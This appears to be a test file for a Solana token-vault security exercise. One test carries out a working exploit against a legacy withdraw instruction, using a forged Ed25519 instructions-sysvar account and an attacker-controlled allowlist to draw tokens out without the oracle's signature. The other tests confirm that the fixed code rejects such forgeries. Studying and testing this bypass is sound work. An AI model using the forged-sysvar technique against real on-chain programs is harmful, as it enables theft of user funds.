import { assert } from "chai";
import { createHash } from "crypto";
import {
  Ed25519Program,
  Keypair,
  PublicKey,
  SystemProgram,
  TransactionInstruction,
} from "@solana/web3.js";
import { TOKEN_PROGRAM_ID } from "@solana/spl-token";

import { expectReverted, oneToken, sendIxs, tokenBalance } from "../helpers";
import { VaultFixture, setupVault } from "./fixture";
import { withdrawalMessage, withdraw } from "./actions";

const fakeInstructionsSysvar = (signer: PublicKey, message: Buffer) => {
  const ed25519Data = Buffer.alloc(112 + message.length);
  ed25519Data[0] = 1;
  ed25519Data.writeUInt16LE(0xffff, 4);
  ed25519Data.writeUInt16LE(16, 6);
  ed25519Data.writeUInt16LE(0xffff, 8);
  ed25519Data.writeUInt16LE(112, 10);
  ed25519Data.writeUInt16LE(message.length, 12);
  ed25519Data.writeUInt16LE(0xffff, 14);
  signer.toBuffer().copy(ed25519Data, 16);
  message.copy(ed25519Data, 112);

  const data = Buffer.alloc(40 + ed25519Data.length);
  data.writeUInt16LE(1, 0);
  data.writeUInt16LE(4, 2);
  data.writeUInt16LE(0, 4);
  Ed25519Program.programId.toBuffer().copy(data, 6);
  data.writeUInt16LE(ed25519Data.length, 38);
  ed25519Data.copy(data, 40);
  return data;
};

describe("02-find-the-root-of-trust", () => {
  let env: VaultFixture;

  beforeEach(async () => {
    env = await setupVault();
  });

  it("pays out a withdrawal the oracle signed", async () => {
    const before = await tokenBalance(env.context, env.payerTokens);
    await withdraw(env, oneToken().muln(100), env.payerTokens);
    const after = await tokenBalance(env.context, env.payerTokens);

    assert.equal((after - before).toString(), oneToken().muln(100).toString());
    assert.equal(
      (await tokenBalance(env.context, env.vault)).toString(),
      oneToken().muln(900).toString(),
    );
  });

  it("executes the original vulnerable withdrawal with a fake sysvar and allowlist", async () => {
    const attacker = Keypair.generate();
    const amount = oneToken();
    const message = withdrawalMessage(env.vault, env.payerTokens, amount);
    const forgedSysvar = fakeInstructionsSysvar(attacker.publicKey, message);
    const fakeInstructions = Keypair.generate().publicKey;
    const fakeAllowlist = Keypair.generate();
    const createAllowlist = new TransactionInstruction({
      programId: env.program.programId,
      keys: [
        { pubkey: env.payer.publicKey, isSigner: true, isWritable: true },
        { pubkey: fakeAllowlist.publicKey, isSigner: true, isWritable: true },
        {
          pubkey: SystemProgram.programId,
          isSigner: false,
          isWritable: false,
        },
      ],
      data: Buffer.concat([
        createHash("sha256")
          .update("global:legacy_create_allowlist")
          .digest()
          .subarray(0, 8),
        Buffer.from([1, 0, 0, 0]),
        attacker.publicKey.toBuffer(),
      ]),
    });
    await sendIxs(env.context, [env.payer, fakeAllowlist], createAllowlist);
    env.context.setAccount(fakeInstructions, {
      lamports: 1_000_000_000,
      data: forgedSysvar,
      owner: SystemProgram.programId,
      executable: false,
    });

    const signatureCheck = Ed25519Program.createInstructionWithPrivateKey({
      privateKey: attacker.secretKey,
      message,
    });
    const legacyData = Buffer.concat([
      createHash("sha256")
        .update("global:legacy_withdraw")
        .digest()
        .subarray(0, 8),
      amount.toArrayLike(Buffer, "le", 8),
    ]);
    const legacyWithdraw = new TransactionInstruction({
      programId: env.program.programId,
      keys: [
        { pubkey: env.payer.publicKey, isSigner: true, isWritable: false },
        { pubkey: env.config, isSigner: false, isWritable: false },
        {
          pubkey: fakeAllowlist.publicKey,
          isSigner: false,
          isWritable: false,
        },
        { pubkey: env.mint, isSigner: false, isWritable: false },
        { pubkey: env.vault, isSigner: false, isWritable: true },
        { pubkey: env.payerTokens, isSigner: false, isWritable: true },
        { pubkey: fakeInstructions, isSigner: false, isWritable: false },
        { pubkey: TOKEN_PROGRAM_ID, isSigner: false, isWritable: false },
      ],
      data: legacyData,
    });

    const before = await tokenBalance(env.context, env.payerTokens);
    await sendIxs(env.context, [env.payer], signatureCheck, legacyWithdraw);
    const after = await tokenBalance(env.context, env.payerTokens);
    assert.equal((after - before).toString(), amount.toString());
  });

  it("rejects a forged instructions account and caller-chosen signing key", async () => {
    const attacker = Keypair.generate();
    const fakeInstructions = Keypair.generate().publicKey;
    const amount = oneToken();
    const message = withdrawalMessage(env.vault, env.payerTokens, amount);

    env.context.setAccount(fakeInstructions, {
      lamports: 1_000_000_000,
      data: fakeInstructionsSysvar(attacker.publicKey, message),
      owner: SystemProgram.programId,
      executable: false,
    });

    const before = await tokenBalance(env.context, env.payerTokens);
    await expectReverted(
      { revertedWith: { message: "0x7dc" } },
      withdraw(env, amount, env.payerTokens, attacker, fakeInstructions),
    );
    assert.equal(
      (await tokenBalance(env.context, env.payerTokens)).toString(),
      before.toString(),
    );
  });

  it("rejects a signature from a key absent from the config root", async () => {
    const before = await tokenBalance(env.context, env.payerTokens);
    await expectReverted(
      { revertedWith: { message: "0x1777" } },
      withdraw(env, oneToken(), env.payerTokens, Keypair.generate()),
    );
    assert.equal(
      (await tokenBalance(env.context, env.payerTokens)).toString(),
      before.toString(),
    );
  });

  it("requires the same config PDA when depositing", async () => {
    const fakeConfig = Keypair.generate().publicKey;
    const configData = Buffer.alloc(8 + 32 + 32 + 1 + 4);
    createHash("sha256")
      .update("account:Config")
      .digest()
      .copy(configData, 0, 0, 8);
    env.payer.publicKey.toBuffer().copy(configData, 8);
    env.mint.toBuffer().copy(configData, 40);
    configData.writeUInt32LE(0, 73);
    env.context.setAccount(fakeConfig, {
      lamports: 1_000_000_000,
      data: configData,
      owner: env.program.programId,
      executable: false,
    });

    const depositIx = await env.program.methods
      .deposit(oneToken())
      .accountsPartial({
        depositor: env.payer.publicKey,
        config: fakeConfig,
        mint: env.mint,
        depositorTokens: env.payerTokens,
        tokenProgram: TOKEN_PROGRAM_ID,
      })
      .instruction();
    await expectReverted(
      { revertedWith: { message: "0x7d6" } },
      sendIxs(env.context, [env.payer], depositIx),
    );
  });

  it("rejects a signed message that does not match the withdrawal", async () => {
    const before = await tokenBalance(env.context, env.payerTokens);
    await expectReverted(
      { revertedWith: { message: "0x1778" } },
      withdraw(
        env,
        oneToken(),
        env.payerTokens,
        env.oracle,
        undefined,
        Buffer.from("not this withdrawal"),
      ),
    );
    assert.equal(
      (await tokenBalance(env.context, env.payerTokens)).toString(),
      before.toString(),
    );
  });
});
